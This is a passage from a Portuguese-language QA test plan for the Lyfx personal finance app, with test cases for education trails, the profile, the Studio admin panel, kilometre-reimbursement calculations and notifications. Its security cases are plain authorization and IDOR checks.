**Resultado esperado:** Despesa vencida com fundo vermelho de alerta. Widget no dashboard exibe badge de pendentes.

---

### B-04 — Excluir bem (cascade)
**Prioridade:** MÉDIO
**Resultado esperado:** Bem e todas as despesas associadas removidos. Widget do dashboard atualiza.

---

## 16. Educação

### ED-01 — Acessar hub de educação
**Prioridade:** ALTO
**Resultado esperado:** Hub carrega com as 5 trilhas. A trilha correspondente ao perfil atual está destacada como "Recomendada".

---

### ED-02 — Verificar trilha recomendada baseada no score
**Prioridade:** ALTO
**Pré-condições:** Score entre 60–79 (perfil "stable")
**Resultado esperado:** Trilha "stable" destacada. As outras 4 sem destaque.

---

### ED-03 — Verificar barra de progresso por trilha
**Prioridade:** MÉDIO
**Resultado esperado:** Barra exibe percentual correto (ex: 10% para 2/20 concluídas).

---

### ED-04 — Abrir pílula e verificar seções tipadas
**Prioridade:** ALTO
**Resultado esperado:** Seções com estilos visuais distintos: `concept` (neutro), `why` (âmbar), `how` (verde).

---

### ED-05 — Responder quiz — opção correta
**Prioridade:** ALTO
**Resultado esperado:** Header do modal verde com "Resposta correta!". Opção selecionada destaca em verde com ✓.

---

### ED-06 — Responder quiz — opção incorreta
**Prioridade:** ALTO
**Resultado esperado:** Header vermelho "Resposta incorreta". Opção clicada em vermelho com ✗. Opção correta em verde.

---

### ED-07 — Bloqueio de opções na etapa de correção
**Prioridade:** MÉDIO
**Resultado esperado:** Todas as opções têm `disabled`. Nenhuma ação ao clicar. Seleção original não muda.

---

### ED-08 — Concluir pílula pela primeira vez
**Prioridade:** CRÍTICO
**Resultado esperado:** Action `completePill` chamada. Registro salvo em `PillProgress`. Barra de progresso da trilha aumenta em 1.

---

### ED-09 — Pílula já concluída — modo releitura
**Prioridade:** ALTO
**Resultado esperado:** Banner verde com data de conclusão. Botão "Rever Quiz" (não cyan). Progresso não reescrito.

---

### ED-10 — alreadyCompleted: true — sem duplicata no banco
**Prioridade:** CRÍTICO
**Resultado esperado:** Segunda chamada de `completePill` retorna `{ alreadyCompleted: true }`. Sem registro duplicado em `PillProgress`.

---

### ED-11 — Sugestão de próxima pílula no hub
**Prioridade:** MÉDIO
**Resultado esperado:** `NextPillCard` exibe próxima pílula não concluída. Qualquer clique em qualquer ponto do card navega corretamente.

---

### ED-12 — Streak semanal: contagem correta
**Prioridade:** ALTO
**Resultado esperado:** Streak exibido como "4 semanas" com 4 blocos coloridos no histórico de 12 semanas.

---

### ED-13 — Semana corrente sem atividade não quebra streak
**Prioridade:** ALTO
**Resultado esperado:** Streak de 3 semanas permanece enquanto a semana atual não terminou.

---

### ED-14 — Trilha muda quando score de saúde muda
**Prioridade:** ALTO
**Resultado esperado:** Trilha recomendada atualiza para corresponder ao novo perfil de saúde.

---

### ED-15 — Timer silencioso registrado corretamente
**Prioridade:** MÉDIO
**Resultado esperado:** `timeSpentSeconds` salvo é ≥ 30 segundos após aguardar 30s. Valor exibido bate com o banco.

---

### ED-16 — Fluxo completo do modal de quiz
**Prioridade:** CRÍTICO
**Passos:** Abrir pílula → clicar "Responder Quiz" → selecionar opção → etapa correção → "Continuar" → etapa conclusão → "Continuar"
**Resultado esperado:** Cada etapa transita corretamente. Botão "Registrando..." durante submit. Redirecionamento para `/education`. Fechar no X (etapa 1) não salva.

---

## 17. Perfil

### PF-01 — Upload de avatar
**Prioridade:** MÉDIO
**Resultado esperado:** Imagem redimensionada para 200×200px no cliente. Avatar atualizado no UserMenu. Sem envio de arquivo original ao servidor.

---

### PF-02 — Auto-fill via ViaCEP
**Prioridade:** MÉDIO
**Passos:** Inserir CEP `01310-100` e clicar na lupa
**Resultado esperado:** Logradouro, Cidade e Estado preenchidos automaticamente. Número/Complemento permanece vazio.

---

### PF-03 — CEP inválido
**Prioridade:** MÉDIO
**Resultado esperado:** Mensagem de erro indicando CEP não encontrado. Campos de endereço inalterados.

---

### PF-04 — Trocar senha com senha atual correta
**Prioridade:** ALTO
**Resultado esperado:** Senha alterada. Login com nova senha funciona. Login com senha antiga falha.

---

### PF-05 — Trocar senha com senha atual incorreta
**Prioridade:** ALTO
**Resultado esperado:** Erro "Senha atual incorreta". Senha não alterada.

---

## 18. Studio G2

> Rota: `/studio` · Actions: `adminLogin`, `adminLogout`, `adminCreateUser`, `adminDeleteUser`, `adminResetPassword`, `getStudioData`, `getAppConfig`, `setAppConfig`, `saveAdminNotes`, `adminSendNotification`, `adminGetManualNotifications`, `getLiveSchema`, `getDocumentation`, `getServerMetrics`

### 18.1 Autenticação do Studio

### ST-01 — Acessar Studio sem senha
**Prioridade:** ALTO
**Resultado esperado:** Formulário de senha exibido. Conteúdo do painel não visível.

---

### ST-02 — Login com senha correta (`ADMIN_SECRET`)
**Prioridade:** ALTO
**Resultado esperado:** Acesso ao painel com todas as abas. Cookie `lyfx_admin` criado com `httpOnly`, `path: /studio`, `maxAge: 2h`.

---

### ST-03 — Login com senha incorreta
**Prioridade:** ALTO
**Resultado esperado:** Mensagem "Senha incorreta." Acesso negado. Cookie de admin não criado.

---

### ST-04 — Sessão de usuário normal persiste após entrar no Studio
**Prioridade:** MÉDIO
**Resultado esperado:** Sessão do usuário normal permanece ativa após login no Studio em outra aba.

---

### ST-05 — Logout do Studio encerra ambas as sessões
**Prioridade:** ALTO
**Resultado esperado:** Cookie do Studio removido E cookie `lyfx_session` do usuário também removido. Redirecionamento para `/`.

---

### ST-06 — Sessão Studio expira após 2h
**Prioridade:** MÉDIO
**Resultado esperado:** Sessão expirada ao manipular data do cookie. Redirecionamento para formulário de senha.

---

### ST-07 — requireAdmin em Server Action — sem cookie de admin
**Prioridade:** CRÍTICO
**Passos:** Via fetch, chamar `adminResetPassword` sem cookie `lyfx_admin`
**Resultado esperado:** Action lança `Error("Unauthorized.")`. Operação não executada.

---

### 18.2 Aba Painel

### ST-08 — Verificar métricas do sistema (6 cards)
**Prioridade:** MÉDIO
**Resultado esperado:** Cards exibem: usuários cadastrados, total de registros, espaço em disco, planos ativos, versão dev e versão prod.

---

### ST-09 — Gauges operacionais (RAM, heap, CPU)
**Prioridade:** MÉDIO
**Resultado esperado:** Gauges SVG renderizam valores de RAM %, heap % e loadAvg. Sem crash. Valores dentro de 0–100%.

---

### ST-10 — Ativar modo manutenção
**Prioridade:** ALTO
**Passos:** Ativar toggle de modo manutenção; acessar `/dashboard` em outra aba
**Resultado esperado:** Banner amarelo de manutenção aparece no topo de todas as telas do app. Sem reinicialização do servidor.

---

### ST-11 — Desativar modo manutenção
**Prioridade:** ALTO
**Resultado esperado:** Banner de manutenção desaparece das telas do app imediatamente.

---

### ST-12 — Editar mensagem do banner de manutenção
**Prioridade:** MÉDIO
**Resultado esperado:** Texto do banner atualizado em todas as telas após salvar. Sem reload do servidor.

---

### ST-13 — Versões dev e prod exibidas simultaneamente
**Prioridade:** MÉDIO
**Pré-condições:** Worktree `lyfx-production/` existente
**Resultado esperado:** Card exibe branch e commit hash de dev E de prod em colunas separadas.

---

### 18.3 Aba Usuários

### ST-14 — Listar usuários com avatar, nome, e-mail e last seen
**Prioridade:** MÉDIO
**Resultado esperado:** Tabela/lista exibe avatar, nome, e-mail, data de cadastro e "visto por último".

---

### ST-15 — Criar usuário via Studio
**Prioridade:** ALTO
**Passos:** Preencher Nome, E-mail e Senha; confirmar criação
**Resultado esperado:** Usuário criado com plano default. Notificação de boas-vindas enviada automaticamente (verificar sino do novo usuário após login).

---

### ST-16 — Criar usuário com e-mail já existente
**Prioridade:** ALTO
**Resultado esperado:** Erro "E-mail já cadastrado." Segundo usuário não criado.

---

### ST-17 — Criar usuário com senha menor que 6 caracteres
**Prioridade:** MÉDIO
**Resultado esperado:** Erro "Senha deve ter ao menos 6 caracteres." Usuário não criado.

---

### ST-18 — Reset de senha pelo administrador
**Prioridade:** ALTO
**Passos:** Clicar em reset de senha para um usuário; inserir nova senha; confirmar
**Resultado esperado:** Senha alterada sem conhecer a senha atual. Login com nova senha funciona.

---

### ST-19 — Deletar usuário e verificar cascade completo
**Prioridade:** CRÍTICO
**Resultado esperado:** Usuário e todos os dados associados removidos: `Transaction`, `Tag`, `Budget`, `Goal`, `GoalPayment`, `Settings`, `Liability`, `Institution`, `Account`, `Asset`, `AssetExpense`, `PillProgress`, `Notification`, `KmPeriod`, `KmRoute`, `KmReceipt`, `KmExpense`, `KmPlace`.

---

### ST-20 — Acessar Studio com sessão de usuário normal (sem cookie admin)
**Prioridade:** ALTO
**Resultado esperado:** Formulário de senha do Studio exibido. O cookie `lyfx_session` do usuário normal não concede acesso ao Studio.

---

### 18.4 Aba Planos

### ST-21 — Criar planos Full e Insider via botão "Criar planos"
**Prioridade:** ALTO
**Resultado esperado:** Planos Full e Insider criados com módulos corretos. Auto-seed idempotente (clicar novamente não duplica).

---

### ST-22 — Verificar plano Full inclui apenas módulos estáveis
**Prioridade:** ALTO
**Resultado esperado:** Plano Full contém todos os módulos sem `isBeta: true`. Módulos beta não incluídos.

---

### ST-23 — Verificar plano Insider inclui todos os módulos incluindo beta
**Prioridade:** ALTO
**Resultado esperado:** Plano Insider contém todos os módulos do Full mais os marcados como beta.

---

### ST-24 — Atribuir plano a um usuário
**Prioridade:** ALTO
**Passos:** Alterar plano de um usuário de Full para Insider
**Resultado esperado:** Usuário passa a ver módulos beta na sidebar sem reinicialização.

---

### 18.5 Aba Módulos

### ST-25 — Toggle beta de um módulo — ativar
**Prioridade:** ALTO
**Passos:** Na aba Módulos, ativar toggle beta para o módulo "Projeções"
**Resultado esperado:** Chip "Beta" amarelo aparece ao lado de "Projeções" na sidebar de todos os usuários. `betaModules` em `AppConfig` atualizado. Sem restart do servidor.

---

### ST-26 — Toggle beta de um módulo — desativar
**Prioridade:** ALTO
**Resultado esperado:** Chip "Beta" desaparece da sidebar. `AppConfig` atualizado.

---

### ST-27 — Módulo desativado no plano não aparece na sidebar
**Prioridade:** CRÍTICO
**Passos:** Remover módulo `reports` do plano Full; logar com usuário Full
**Resultado esperado:** Item "Relatórios" não aparece na sidebar. Tentar acessar `/reports` diretamente resulta em redirect.

---

### 18.6 Aba Notas

### ST-28 — Salvar nota com texto simples
**Prioridade:** MÉDIO
**Passos:** Digitar texto na aba Notas; pressionar Ctrl+S ou clicar em salvar
**Resultado esperado:** Texto salvo em `AppConfig.adminNotes`. Ao recarregar o Studio, o texto persiste.

---

### ST-29 — Slash commands no editor de notas
**Prioridade:** BAIXO
**Passos:** Digitar `/h1` no editor
**Resultado esperado:** Texto transformado para heading H1. Slash commands funcionam conforme documentado.

---

### ST-30 — Atalhos de teclado no editor de notas
**Prioridade:** BAIXO
**Passos:** Selecionar texto; pressionar Ctrl+B
**Resultado esperado:** Texto formatado em negrito. Ctrl+I → itálico.

---

### 18.7 Aba Notificações

### ST-31 — Enviar broadcast para todos os usuários
**Prioridade:** ALTO
**Passos:** Selecionar "Todos os usuários"; inserir título e mensagem; enviar
**Resultado esperado:** Notificação criada para cada usuário. `adminSendNotification` retorna `{ ok: true, count: N }`. Badge no sino de todos os usuários atualiza.

---

### ST-32 — Enviar broadcast para usuários de um plano
**Prioridade:** ALTO
**Passos:** Selecionar tipo "Por plano" → selecionar plano Full
**Resultado esperado:** Apenas usuários do plano Full recebem a notificação. Usuários de outros planos não recebem.

---

### ST-33 — Enviar notificação para usuário específico
**Prioridade:** MÉDIO
**Resultado esperado:** Apenas o usuário selecionado recebe a notificação.

---

### ST-34 — Histórico de broadcasts exibe contagem lidas/total
**Prioridade:** MÉDIO
**Resultado esperado:** Cada entrada do histórico exibe: título, data, total de destinatários e quantos já leram.

---

### ST-35 — Excluir broadcast do histórico
**Prioridade:** MÉDIO
**Passos:** Clicar em excluir em um broadcast com `broadcastId`
**Resultado esperado:** Todas as notificações do grupo (`WHERE broadcastId = ?`) removidas. Histórico atualiza. Badge nos sinos dos usuários decrementa.

---

### ST-36 — Título ou mensagem vazio bloqueado
**Prioridade:** MÉDIO
**Resultado esperado:** `adminSendNotification` retorna `{ error: "Título obrigatório." }` ou `{ error: "Mensagem obrigatória." }`. Nenhuma notificação criada.

---

### ST-37 — Broadcast com zero destinatários
**Prioridade:** MÉDIO
**Passos:** Selecionar plano sem usuários atribuídos
**Resultado esperado:** `adminSendNotification` retorna `{ error: "Nenhum destinatário encontrado." }`. Nenhuma notificação criada.

---

### 18.8 Aba Dados, Schema e Documentação

### ST-38 — Filtrar dados por usuário na aba Dados
**Prioridade:** MÉDIO
**Resultado esperado:** Combobox exibe todos os usuários. Ao selecionar, exibe contagem de registros e transações recentes do usuário selecionado.

---

### ST-39 — Visão global da aba Dados (sem usuário selecionado)
**Prioridade:** MÉDIO
**Resultado esperado:** Exibe as 10 transações mais recentes de todo o sistema.

---

### ST-40 — Renderização do DOCUMENTATION.md na aba Docs
**Prioridade:** BAIXO
**Resultado esperado:** Documentação renderizada com Markdown. Scroll suave ao clicar no TOC lateral. Índice exibe h2, h3, h4 com indentação progressiva.

---

### ST-41 — Diagrama ERD na aba Schema
**Prioridade:** BAIXO
**Resultado esperado:** Tabelas expandíveis/colapsáveis. Linhas de relação entre tabelas. Sem crash no carregamento.

---

## 19. Reembolso Especial (CS-17)

> Rota: `/km-reimbursement` · Actions: `createKmPeriod`, `updateKmPeriod`, `deleteKmPeriod`, `createKmRoute`, `createKmRoutesBulk`, `updateKmRoute`, `deleteKmRoute`, `createKmReceipt`, `updateKmReceipt`, `deleteKmReceipt`, `createKmExpense`, `deleteKmExpense`, `submitPeriod`, `reopenPeriod`, `getKmConfig`, `saveKmConfig`, `getKmPlaces`, `createKmPlace`, `updateKmPlace`, `deleteKmPlace`

### 19.1 Happy Path — Fluxo completo de um período

### KM-01 — Criar período de reembolso
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário logado com módulo `km-reimbursement` habilitado
**Passos:**
1. Acessar `/km-reimbursement`
2. Clicar em "Novo período"
3. Preencher Nome: `Maio 2026`, Início: `01/05/2026`, Fim: `31/05/2026`, Combustível: `Gasolina`
4. Salvar
**Resultado esperado:** Período criado com status `open`. Aparece na lista de períodos. Totais zerados (kmAmount = 0, grandTotal = 0).

---

### KM-02 — Adicionar trajeto com Google Maps integrado
**Prioridade:** CRÍTICO
**Pré-condições:** Período aberto. `NEXT_PUBLIC_GOOGLE_MAPS_API_KEY` configurada
**Passos:**
1. Abrir o período
2. Na aba Trajetos, clicar em "Novo trajeto"
3. Informar Origem: `Av. Paulista, 1000, São Paulo`, Destino: `Av. Brasil, 500, São Paulo`
4. Verificar cálculo automático de distância via Google Maps
5. Confirmar km calculado (editável)
6. Salvar
**Resultado esperado:** Trajeto criado com `km` preenchido (valor sugerido pelo Maps). `routePolyline` salvo. Totais do período recalculados via `recalcPeriodInternal`.

---

### KM-03 — Adicionar trajeto sem API key do Google Maps (fallback)
**Prioridade:** ALTO
**Pré-condições:** `NEXT_PUBLIC_GOOGLE_MAPS_API_KEY` não configurada ou inválida
**Passos:**
1. Adicionar trajeto informando km manualmente: `45.5`
**Resultado esperado:** Trajeto criado com `routePolyline: null`. Sem mensagem de erro fatal. Funciona sem o Maps. Totais recalculados corretamente com o km manual.

---

### KM-04 — Adicionar múltiplos trajetos em bulk
**Prioridade:** ALTO
**Passos:** Usar `createKmRoutesBulk` para adicionar 3 trajetos de uma vez
**Resultado esperado:** 3 `KmRoute` criados. `recalcPeriodInternal` chamado uma vez (não 3). `totalKm` = soma dos 3.

---

### KM-05 — Adicionar nota de combustível
**Prioridade:** CRÍTICO
**Passos:**
1. Na aba Combustível, clicar em "Nova nota"
2. Data: `15/05/2026`, Tipo: `Gasolina`, Litros: `30`, Valor total: `R$ 210,00`
3. Salvar
**Resultado esperado:** Nota criada. `fuelPriceAvg` recalculado = 210/30 = R$ 7,00/L. `ratePerKm` = 7,00 × 0,25 = R$ 1,75/km. `kmAmount` = totalKm × 1,75.

---

### KM-06 — Fórmula de preço médio ponderado (múltiplas notas)
**Prioridade:** CRÍTICO
**Pré-condições:** Período com 2 notas de combustível
**Passos:**
1. Nota 1: 30L a R$ 210,00 (R$ 7,00/L)
2. Nota 2: 20L a R$ 150,00 (R$ 7,50/L)
**Resultado esperado:** `fuelPriceAvg` = (210 + 150) / (30 + 20) = 360 / 50 = **R$ 7,20/L** (média ponderada, não aritmética simples).

---

### KM-07 — Adicionar despesa extra (pedágio)
**Prioridade:** ALTO
**Passos:** Adicionar despesa tipo "Pedágio", valor `R$ 45,80`
**Resultado esperado:** `extraAmount` do período atualizado. `grandTotal` = kmAmount + 45,80.

---

### KM-08 — Verificar resumo com todos os cálculos
**Prioridade:** CRÍTICO
**Pré-condições:** Período com trajetos (500km), 1 nota gasolina (50L, R$ 350), 1 despesa extra (R$ 45,80)
**Passos:** Acessar aba Resumo
**Resultado esperado:**
- `fuelPriceAvg` = 350/50 = R$ 7,00/L
- `ratePerKm` = 7,00 × 0,25 = R$ 1,75/km
- `kmAmount` = 500 × 1,75 = R$ 875,00
- `extraAmount` = R$ 45,80
- `grandTotal` = R$ 920,80
- Validação combustível: R$ 350 ≥ 15% × R$ 875 = R$ 131,25 → VERDE

---

### KM-09 — Submeter período (D+5 dias úteis)
**Prioridade:** CRÍTICO
**Pré-condições:** Período aberto com grandTotal > 0
**Passos:**
1. Clicar "Marcar como enviado"
2. Confirmar submissão
**Resultado esperado:**
- `KmPeriod.status` → `submitted`
- `submittedAt` registrado
- `expectedPayAt` = submittedAt + 5 dias úteis (pulando sábado e domingo)
- Transaction criada: `type: "credit"`, `category: "credit_variable"`, `amount: grandTotal`, `date: expectedPayAt`, `description: "Reembolso Especial - Maio 2026"`
- `transactionId` salvo no `KmPeriod`
- Transaction aparece em `/transactions` no mês do D+5

---

### KM-10 — D+5 quando submetido na sexta-feira
**Prioridade:** CRÍTICO
**Pré-condições:** Data de submissão = sexta-feira
**Passos:** Submeter período com `paymentDays = 5`
**Resultado esperado:** `expectedPayAt` = quarta-feira da semana seguinte (pula sábado + domingo + segunda + terça + quarta = 5 dias úteis). Verificar com `addBusinessDays`: `getDay() !== 0 && getDay() !== 6`.

---

### KM-11 — D+5 quando submetido na quinta-feira
**Prioridade:** ALTO
**Resultado esperado:** `expectedPayAt` = quinta-feira da semana seguinte (qui→sex = 1, seg = 2, ter = 3, qua = 4, qui = 5).

---

### KM-11b — D+5 com feriado nacional no meio do prazo (CS-25)
**Prioridade:** ALTO
**Pré-condições:** Período submetido em dia com feriado nacional nos próximos 5 dias úteis (ex: submeter na segunda-feira da semana do Corpus Christi, que cai na quinta)
**Passos:** Submeter período; verificar `expectedPayAt`
**Resultado esperado:** `expectedPayAt` pula o feriado — cai na sexta ou na semana seguinte conforme os dias úteis restantes. Não cai no dia do feriado.

---

### KM-11c — D+5 com BrasilAPI offline (fallback CS-25)
**Prioridade:** MÉDIO
**Simulação:** Bloquear `https://brasilapi.com.br` no hosts ou desconectar rede durante o submit
**Resultado esperado:** Submissão conclui normalmente. `expectedPayAt` calculado por sáb/dom apenas (sem feriados). Nenhum erro exibido ao usuário.

---

### KM-11d — D+5 com `paymentDays = 0` (BVA CS-25)
**Prioridade:** BAIXO
**Pré-condições:** Configurar `KmConfig.paymentDays = 0` via settings
**Resultado esperado:** `expectedPayAt` = data de submissão (sem avançar dias). Sem loop infinito, sem crash.

---

### KM-12 — Reabrir período (desfaz submissão)
**Prioridade:** CRÍTICO
**Pré-condições:** Período com status `submitted` e `transactionId` associado
**Passos:** Clicar "Reabrir período"
**Resultado esperado:**
- `KmPeriod.status` → `open`
- `submittedAt: null`, `expectedPayAt: null`, `transactionId: null`
- Transaction associada deletada via `db.transaction.deleteMany({ where: { id: period.transactionId, userId } })`
- Transaction **não aparece mais** em `/transactions`

---

### 19.2 Edge Cases

### KM-13 — Validação mínimo 15% notas de combustível — REPROVADO
**Prioridade:** CRÍTICO
**Pré-condições:** `minFuelPct = 0.15`. Período com 500km, ratePerKm = R$ 1,75 (kmAmount = R$ 875). Nota de combustível = R$ 100 (< 15% × 875 = R$ 131,25)
**Passos:** Verificar aba Resumo; tentar submeter
**Resultado esperado:** Indicador de validação exibe VERMELHO com texto indicando insuficiência. O resumo exibe o valor mínimo exigido (R$ 131,25) vs. o apresentado (R$ 100). A submissão deve ser bloqueada ou alertada com aviso claro.

---

### KM-14 — Validação mínimo 15% — APROVADO (exato)
**Prioridade:** ALTO
**Pré-condições:** Nota de combustível = exatamente 15% do kmAmount
**Resultado esperado:** Indicador VERDE. Submissão liberada.

---

### KM-15 — Período sem trajetos — recalc retorna zeros
**Prioridade:** ALTO
**Passos:** Criar período; não adicionar trajetos; verificar resumo
**Resultado esperado:** `totalKm = 0`, `fuelPriceAvg = 0`, `ratePerKm = 0`, `kmAmount = 0`, `grandTotal = 0`. Sem divisão por zero no cálculo de `fuelPriceAvg` (guarda `if totalLiters > 0`).

---

### KM-16 — Deletar único trajeto — totais voltam a zero
**Prioridade:** ALTO
**Pré-condições:** Período com 1 trajeto de 100km, 1 nota de combustível
**Passos:** Deletar o único trajeto
**Resultado esperado:** `recalcPeriodInternal` chamado. `totalKm = 0`, `kmAmount = 0`. `grandTotal` = apenas extraAmount (se houver). Sem crash.

---

### KM-17 — Deletar única nota de combustível — fuelPriceAvg = 0
**Prioridade:** ALTO
**Pré-condições:** Período com 1 nota de combustível
**Passos:** Deletar a única nota
**Resultado esperado:** `totalLiters = 0` → `fuelPriceAvg = 0` (guarda do `if totalLiters > 0`). `ratePerKm = 0`. `kmAmount = 0`. Sem crash.

---

### KM-18 — Combustível dominante determina taxa (etanol vs gasolina)
**Prioridade:** ALTO
**Pré-condições:** `gasolineRate = 0.25`, `ethanolRate = 0.36`
**Passos:** Adicionar nota gasolina (10L) e nota etanol (15L)
**Resultado esperado:** Etanol domina (15L > 10L). `rate = 0.36`. `ratePerKm = fuelPriceAvg × 0.36`. Verificar que o cálculo usa etanol, não gasolina.

---

### KM-19 — Editar trajeto — polyline preservada se mapa não foi reaberto
**Prioridade:** MÉDIO
**Pré-condições:** Trajeto com `routePolyline` salvo
**Passos:** Editar apenas a descrição do trajeto sem reabrir o mapa
**Resultado esperado:** `routePolyline` do banco preservado (não sobrescrito por null). Verificar lógica: `poly = data.routePolyline ?? route.routePolyline ?? fetchDefault(...)`.

---

### KM-20 — Submeter período já submetido (idempotência)
**Prioridade:** MÉDIO
**Passos:** Chamar `submitPeriod` em período com status `submitted`
**Resultado esperado:** Action retorna imediatamente (`if period.status !== "open" return`). Nenhuma Transaction duplicada criada.

---

### KM-21 — Reabrir período não submetido
**Prioridade:** MÉDIO
**Passos:** Chamar `reopenPeriod` em período com status `open`
**Resultado esperado:** Action retorna imediatamente (`if period.status !== "submitted" return`). Sem erro.

---

### KM-22 — Deletar período com transaction associada
**Prioridade:** ALTO
**Pré-condições:** Período submetido com `transactionId` associado
**Passos:** Deletar o período
**Resultado esperado:** Transaction associada também deletada via `db.transaction.deleteMany`. Período removido. Sem registro órfão em Transaction.

---

### KM-23 — Período com grandTotal = 0 submetido
**Prioridade:** MÉDIO
**Pré-condições:** Período sem trajetos e sem despesas (grandTotal = 0)
**Passos:** Tentar submeter
**Resultado esperado:** Transaction criada com `amount: 0` (ou submissão bloqueada com aviso). Sem crash. Sem valor negativo.

---

### 19.3 Lugares Salvos

### KM-24 — Criar lugar salvo
**Prioridade:** ALTO
**Passos:** Em `/km-reimbursement/places`, criar lugar "Casa → Sede" com origem, destino, kmGoing = 25, kmReturn = 25
**Resultado esperado:** Lugar criado. Aparece na lista de lugares salvos ordenada por nome.

---

### KM-25 — Usar lugar salvo para preencher trajeto
**Prioridade:** ALTO
**Passos:** Na aba Trajetos de um período, clicar no lugar salvo "Casa → Sede"
**Resultado esperado:** Campos origem, destino e km preenchidos automaticamente. Usuário confirma sem redigitar.

---

### KM-26 — Editar lugar salvo
**Prioridade:** MÉDIO
**Resultado esperado:** Alterações salvas. Lista atualiza. Verificar isolamento por userId.

---

### KM-27 — Excluir lugar salvo
**Prioridade:** MÉDIO
**Resultado esperado:** Lugar removido. `db.kmPlace.deleteMany({ where: { id, userId } })` confirma isolamento.

---

### 19.4 Configurações KM

### KM-28 — Salvar configurações personalizadas
**Prioridade:** ALTO
**Passos:** Em `/km-reimbursement/settings`, alterar `gasolineRate = 0.30`, `minFuelPct = 0.20`, `paymentDays = 10`
**Resultado esperado:** Config salva via upsert. Próximo período calculado com os novos valores.

---

### KM-29 — Config inexistente cria default automaticamente
**Prioridade:** MÉDIO
**Passos:** Usuário novo sem `KmConfig` existente; acessar `/km-reimbursement/settings`
**Resultado esperado:** `getKmConfig` cria default: `gasolineRate: 0.25`, `ethanolRate: 0.36`, `minFuelPct: 0.15`, `paymentDays: 5`. Sem erro.

---

### 19.5 Segurança e Isolamento

### KM-30 — IDOR: acessar período de outro usuário
**Prioridade:** CRÍTICO
**Passos:** Logar como Usuário B; chamar `getKmPeriod(idDoPeriodoDeA)`
**Resultado esperado:** Retorna `null`. `WHERE { id, userId }` garante que apenas o dono vê o período.

---

### KM-31 — IDOR: deletar trajeto de outro usuário
**Prioridade:** CRÍTICO
**Passos:** Logar como Usuário B; chamar `deleteKmRoute(idDoTrajutoDeA)`
**Resultado esperado:** `db.kmRoute.findFirst({ where: { id, userId } })` retorna null. Operação não executada.

---

### KM-32 — Acesso sem sessão
**Prioridade:** CRÍTICO
**Resultado esperado:** Qualquer action KM sem sessão lança `Error("Unauthenticated")` via `requireAuth()`.

---

### 19.6 Critérios de Aceite KM

- [ ] Criar período com nome, datas e combustível
- [ ] Adicionar trajetos com ou sem Google Maps
- [ ] Preço médio ponderado calculado corretamente
- [ ] Taxa por km = fuelPriceAvg × rate (gasolina 25% ou etanol 36%)
- [ ] Totais recalculados automaticamente após cada CRUD de trajeto/nota/despesa
- [ ] Validação 15% notas visível no resumo com indicador verde/vermelho
- [ ] Submissão cria Transaction credit_variable com data D+5 dias úteis
- [ ] D+5 pula corretamente sábados e domingos
- [ ] Reabertura deleta a Transaction associada
- [ ] Deletar período deleta Transaction associada
- [ ] Lugares salvos preenchem trajetos automaticamente
- [ ] Isolamento por userId em todas as entidades KM
- [ ] PDF gerado server-side (disponível após ter trajetos)

---

## 20. Central de Notificações (CS-18/CS-19)

> Actions: `getNotifications`, `getUnreadCount`, `markAsRead`, `markAllAsRead`, `deleteNotification`, `deleteAllNotifications`, `createNotification`, `syncDangerAlerts`

### 20.1 Happy Path — Notificações do Sistema

### NOT-01 — Badge de notificações não lidas
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário com 3 notificações manuais não lidas (`fingerprint: null`, `readAt: null`)
**Passos:** Verificar ícone de sino no canto superior direito
**Resultado esperado:** Badge vermelho com número "3". `getUnreadCount` conta apenas `fingerprint: null`. Alertas financeiros automáticos (fingerprint ≠ null) NÃO inflam o badge.

---

### NOT-02 — Abrir dropdown de notificações
**Prioridade:** ALTO
**Passos:** Clicar no ícone de sino
**Resultado esperado:** Dropdown abre com duas seções: (1) alertas financeiros críticos, (2) notificações do sistema. Notificações não lidas destacadas visualmente.

---

### NOT-03 — Marcar notificação como lida
**Prioridade:** ALTO
**Passos:** Clicar em uma notificação não lida
**Resultado esperado:** `markAsRead` chamado. `readAt` registrado. Destaque visual removido. Badge decrementa em 1.

---

### NOT-04 — Marcar todas como lidas
**Prioridade:** ALTO
**Passos:** Clicar em "Marcar todas como lidas"
**Resultado esperado:** `markAllAsRead` chamado. Todos os `readAt` preenchidos (`fingerprint: null, readAt: null` → `readAt: now`). Badge zerado.

---

### NOT-05 — Excluir notificação individual
**Prioridade:** ALTO
**Passos:** Clicar no botão de excluir de uma notificação
**Resultado esperado:** `deleteNotification` chamado. Notificação removida do dropdown. Badge atualiza.

---

### NOT-06 — deleteNotification não apaga alertas automáticos (fingerprint ≠ null)
**Prioridade:** CRÍTICO
**Passos:** Tentar excluir notificação com `fingerprint != null` via payload manipulado
**Resultado esperado:** `db.notification.deleteMany({ where: { id, userId, fingerprint: null } })` — o filtro `fingerprint: null` impede a exclusão. Alerta automático permanece.

---

### NOT-07 — Limpar todas as notificações
**Prioridade:** ALTO
**Passos:** Clicar em "Limpar tudo"
**Resultado esperado:** `deleteAllNotifications` remove apenas notificações com `fingerprint: null`. Alertas automáticos (fingerprint ≠ null) preservados. Badge zerado.

---

### NOT-08 — Notificação de boas-vindas ao criar usuário via Studio
**Prioridade:** ALTO
**Pré-condições:** Criar novo usuário via Studio
**Passos:** Logar com o novo usuário; verificar sino
**Resultado esperado:** Notificação "Bem-vindo ao Lyfx!" com tipo `success` presente no dropdown. `fingerprint: null` (é notificação manual, não alerta automático).

---

### NOT-09 — Notificação recebida via broadcast do Studio
**Prioridade:** ALTO
**Pré-condições:** Studio logado. Enviar broadcast para usuário específico
**Passos:** Logar com o usuário destinatário; verificar sino
**Resultado esperado:** Notificação do broadcast aparece no dropdown. Badge incrementado. `broadcastId` não-null na notificação.

---

### 20.2 Alertas Automáticos (syncDangerAlerts)

### NOT-10 — syncDangerAlerts: orçamento estourado gera notificação persistente
**Prioridade:** ALTO
**Pré-condições:** Orçamento com gasto ≥ 100% do limite
**Passos:** `syncDangerAlerts(userId)` chamado pelo layout
**Resultado esperado:** Notificação do tipo `danger` criada com `fingerprint: "budget-{id}"`, `expiresAt = now + 7d`, link `/budget`. Badge no sino incrementado.

---

### NOT-11 — syncDangerAlerts: deduplicação por fingerprint
**Prioridade:** CRÍTICO
**Pré-condições:** Orçamento estourado. `syncDangerAlerts` já chamado 1x (fingerprint já existe)
**Passos:** Chamar `syncDangerAlerts` novamente
**Resultado esperado:** Nenhuma notificação duplicada criada. A busca `where: { fingerprint: { not: null }, expiresAt: { gt: now } }` detecta o fingerprint existente e pula a criação.

---

### NOT-12 — syncDangerAlerts: meta em atraso
**Prioridade:** ALTO
**Pré-condições:** GoalPayment com `paid: false`, `dueDate < startOfMonth`
